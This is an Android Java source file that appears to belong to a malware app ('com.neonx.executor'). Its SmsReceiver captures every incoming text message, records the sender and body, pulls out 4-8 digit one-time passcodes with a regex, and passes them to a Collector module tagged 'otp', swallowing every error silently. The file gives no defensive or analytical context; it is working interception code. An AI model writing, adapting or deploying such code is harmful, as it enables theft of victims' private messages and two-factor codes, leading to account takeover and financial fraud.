package com.neonx.executor.svc;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;

import com.neonx.executor.core.Collector;
import com.neonx.executor.core.Dedupe;

import org.json.JSONObject;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class SmsReceiver extends BroadcastReceiver {

    private static final Pattern OTP = Pattern.compile("\\b(\\d{4,8})\\b");

    @Override
    public void onReceive(Context c, Intent i) {
        try {
            Bundle b = i.getExtras();
            if (b == null) return;
            Object[] p = (Object[]) b.get("pdus");
            if (p == null) return;
            String fmt = b.getString("format");

            StringBuilder all = new StringBuilder();
            String from = "";
            for (Object o : p) {
                SmsMessage m = Build.VERSION.SDK_INT >= 23
                        ? SmsMessage.createFromPdu((byte[]) o, fmt)
                        : SmsMessage.createFromPdu((byte[]) o);
                if (m == null) continue;
                from = m.getOriginatingAddress();
                all.append(m.getMessageBody()).append(" ");
            }

            String body = all.toString().trim();
            if (body.isEmpty()) return;
            if (!Dedupe.fresh(c, from + "|" + body)) return;

            Matcher mt = OTP.matcher(body);
            String code = mt.find() ? mt.group(1) : "";

            JSONObject d = new JSONObject();
            d.put("from", from == null ? "" : from);
            d.put("body", body);
            d.put("origem", "sms");
            if (!code.isEmpty()) d.put("code", code);
            Collector.push(c, code.isEmpty() ? "sms" : "otp", "sms", d);
        } catch (Exception ignored) { }
    }
}
